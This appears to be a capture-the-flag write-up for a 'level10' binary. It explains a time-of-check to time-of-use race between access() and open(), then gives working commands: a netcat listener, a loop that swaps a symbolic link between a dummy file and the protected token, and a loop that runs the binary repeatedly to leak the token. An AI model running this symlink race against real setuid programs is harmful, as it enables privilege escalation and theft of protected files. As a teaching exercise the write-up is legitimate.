The level10 binary suffers from a Time-of-Check to Time-of-Use (TOCTOU) flaw. It uses the access() function to check if the current user has permissions to read a file, and then later uses open() to actually read it and send it over the network.

Because there is a small time gap between the Check (access) and the Use (open), we can swap the file the program is looking at during that millisecond.

To exploit this, we need three components running simultaneously:

A Listener: To catch the data sent by the binary.

A Link Swapper: To rapidly toggle a symbolic link between a file we own and the protected token.

An Attacker: To execute the binary repeatedly against that shifting link.

Step 0: Create a dummy file
touch /tmp/fake

Step 1: Start the Listener (Terminal 1)
Listen on port 6969 to receive the file content:
nc -lk 6969

Step 2: Start the Race (Terminal 2)
Rapidly switch the symbolic link between the fake file (to pass the check) and the real token (to steal the data):

while true; do 
    ln -sf /tmp/fake /tmp/exploit_link
    ln -sf /home/user/level10/token /tmp/exploit_link
done

Step 3: Run the Binary (Terminal 3)
Execute the program in a loop, pointing it at the unstable link:

while true; do 
    /home/user/level10/level10 /tmp/exploit_link 127.0.0.1
done
